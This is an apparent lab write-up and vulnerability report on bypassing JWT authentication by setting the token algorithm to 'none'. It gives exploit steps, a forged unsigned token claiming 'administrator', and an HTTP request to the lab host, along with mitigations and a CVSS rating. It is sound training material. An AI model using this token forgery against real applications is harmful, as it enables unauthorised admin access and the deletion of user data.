# Title: JWT Authentication Bypass via Flawed Signature Verification (alg: none)

## Description
The application verifies the JWT signature, but its verification logic is flawed: it accepts tokens whose header specifies the `none` algorithm. The `none` algorithm indicates an *unsecured* JWT with no signature. By changing the algorithm to `none` and removing the signature, an attacker can forge a token with arbitrary claims (e.g., `sub: administrator`) that the server accepts as valid, resulting in authentication bypass and privilege escalation.

## Steps to Exploit
1. Log in as a low-privileged user (`wiener:peter`) and capture the `session` JWT.
2. Confirm `/admin` is inaccessible to non-admins.
3. Modify the JWT **header** algorithm from `RS256`/`HS256` to `none`.
4. Modify the **payload** `sub` claim to `administrator`.
5. Remove the signature but keep the trailing dot (`header.payload.`).
6. Send the forged token and access `/admin`, then delete user `carlos`.

## Proof of Concept

**Original header:**
```json
{"kid":"...","alg":"RS256"}
```

**Tampered header:**
```json
{"alg":"none"}
```

**Tampered payload:**
```json
{"sub":"administrator"}
```

**Forged token (note the empty signature after the final dot):**
```
eyJhbGciOiJub25lIn0.eyJzdWIiOiJhZG1pbmlzdHJhdG9yIn0.
```

**Request:**
```
GET /admin HTTP/1.1
Host: LAB-ID.web-security-academy.net
Cookie: session=eyJhbGciOiJub25lIn0.eyJzdWIiOiJhZG1pbmlzdHJhdG9yIn0.
```

The server accepts the `none`-algorithm token, treats the attacker as `administrator`, and grants admin access. Deleting `carlos` via the admin panel solves the lab.

![8201](images/8201.png)
![8202](images/8202.png)
![8203](images/8203.png)
![8204](images/8204.png)
![8205](images/8205.png)
![8206](images/8206.png)

## Impact
- Forgery of arbitrary, "validly accepted" tokens without knowing any secret/key.
- Full authentication bypass and privilege escalation to administrator.
- Ability to delete users and fully compromise the application.
- Loss of confidentiality, integrity, and availability.

## Mitigation / Remediation
1. Explicitly reject the `none` algorithm; never allow unsecured JWTs.
2. Enforce an allow-list of expected signing algorithms and verify accordingly.
3. Use a hardened, up-to-date JWT library configured with secure defaults.
4. Always validate the signature and standard claims before trusting any data.

## CVSS Score
**CVSS v3.1 Score: 8.1 (High)**
**Vector:** `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N`

### CVSS Justification
- **Attack Vector: Network** — Exploitable remotely via HTTP requests.
- **Attack Complexity: Low** — A standard `alg:none` forgery.
- **Privileges Required: Low** — A self-registerable user obtains the initial token.
- **User Interaction: None** — Fully attacker-driven.
- **Scope: Unchanged** — Impact within the application.
- **Confidentiality Impact: High** — Full access to admin data.
- **Integrity Impact: High** — Admin actions including user deletion/modification.
- **Availability Impact: None** — Not primarily a service-disruption attack.
